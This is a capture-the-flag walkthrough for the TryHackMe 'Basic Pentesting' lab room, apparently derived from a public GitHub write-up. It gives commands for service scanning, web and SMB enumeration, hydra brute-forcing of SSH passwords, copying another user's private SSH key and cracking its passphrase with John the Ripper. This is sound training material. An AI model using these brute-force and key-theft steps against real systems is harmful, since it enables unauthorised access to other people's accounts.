# Basic Pentesting

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-386AA34DE08060F6`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/basic-pentesting.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/basic-pentesting.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

This is a machine that allows you to practise web app hacking and privilege escalation.* A single-task room covering the full pentest lifecycle: reconnaissance → exploitation → lateral movement → privilege escalation. Skills include brute forcing, hash/key cracking, service enumeration, and Linux post-exploitation. Objectives (quiz questions within Task 1): Map exposed services Find the hidden web directory Brute-force SSH credentials for initial access Enumerate and pivot to another user Obtain the final password Connect via TryHackMe VPN or AttackBox before scanning.

## Concept

This is a machine that allows you to practise web app hacking and privilege escalation.* A single-task room covering the full pentest lifecycle: reconnaissance → exploitation → lateral movement → privilege escalation. Skills include brute forcing, hash/key cracking, service enumeration, and Linux post-exploitation. Objectives (quiz questions within Task 1): Map exposed services Find the hidden web directory Brute-force SSH credentials for initial access Enumerate and pivot to another user Obtain the final password Connect via TryHackMe VPN or AttackBox before scanning.

## Objective

Reproduce the documented solution for Basic Pentesting and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nmap — exposed services
- HTTP enumeration
- SMB enumeration
- SMB enumeration (command 2)

## Tools

nmap, gobuster, nikto, file, john, hydra, smbclient

## Phases

### analysis: Nmap — exposed services

A version scan identifies open ports and running services: Typical findings include SSH (22), HTTP (80), SMB (139/445), and Apache Tomcat (8009/8080). Document every open port — each is a potential attack surface.

```bash
nmap -sC -sV
```

### enumeration: HTTP enumeration

The default page shows a maintenance message. View source on the homepage — HTML comments often reference hidden paths (e.g. a "dev note section"). Further web enumeration: Both tools should reveal a hidden directory: /development/ Inside /development/: dev.txt — conversation between users -J and -K mentioning SMB and Apache j.txt — notes that -J uses a weak, policy-violating password (brute-force hint)

```bash
nikto -h http://
gobuster dir -u http:// -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

**Expected:** shows a maintenance message.

### enumeration: SMB enumeration

Samba often leaks usernames through anonymous access: Look for: Anonymous login allowed Readable share (e.g. Anonymous) Connect and list files: staff.txt maps -J → jan and -K → kay — confirming usernames for SSH brute-force.

```bash
enum4linux -a 
# or: enum4linux -U -S -G
```

### enumeration: SMB enumeration (command 2)

Samba often leaks usernames through anonymous access: Look for: Anonymous login allowed Readable share (e.g. Anonymous) Connect and list files: staff.txt maps -J → jan and -K → kay — confirming usernames for SSH brute-force.

```bash
smbclient ///Anonymous
ls
get staff.txt
```

### exploitation: SSH credential brute-force

With usernames jan and kay, attack SSH using rockyou: Alternative: Nmap NSE ssh-brute.nse with user/pass lists. Successful pair grants shell as jan.

```bash
hydra -l jan -P /usr/share/wordlists/rockyou.txt ssh:// -t 4
```

### exploitation: SSH credential brute-force (command 2)

With usernames jan and kay, attack SSH using rockyou: Alternative: Nmap NSE ssh-brute.nse with user/pass lists. Successful pair grants shell as jan.

```bash
ssh jan@
```

### enumeration: Enumerate as jan

jan has limited privileges — home directory may be root-owned. Look for other users and readable files: World-readable SSH private key: /home/kay/.ssh/id_rsa Copy the key to your attack machine: The key is passphrase-protected. Crack with John the Ripper: Login as kay:

```bash
find /home/kay -readable 2>/dev/null
ls -la /home/kay/.ssh/
```

### enumeration: Enumerate as jan (command 2)

jan has limited privileges — home directory may be root-owned. Look for other users and readable files: World-readable SSH private key: /home/kay/.ssh/id_rsa Copy the key to your attack machine: The key is passphrase-protected. Crack with John the Ripper: Login as kay:

```bash
scp jan@:/home/kay/.ssh/id_rsa ./id_rsa
chmod 600 id_rsa
```

### enumeration: Enumerate as jan (command 3)

jan has limited privileges — home directory may be root-owned. Look for other users and readable files: World-readable SSH private key: /home/kay/.ssh/id_rsa Copy the key to your attack machine: The key is passphrase-protected. Crack with John the Ripper: Login as kay:

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
```

### analysis: Final password

In kay's home directory, read the backup file: This string is the room's final answer (not a traditional root.txt flag). What can you do with another user's name? — brute-force their account, search their home directory for secrets, check for readable SSH keys, or attempt credential reuse. Optional: kay is in the sudo group — investigate sudo -l for further escalation practice.

```bash
cat pass.bak
```

## Lessons Learned

- Classic beginner box — teaches methodology over exotic exploits.

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/basic-pentesting.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/basic-pentesting.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
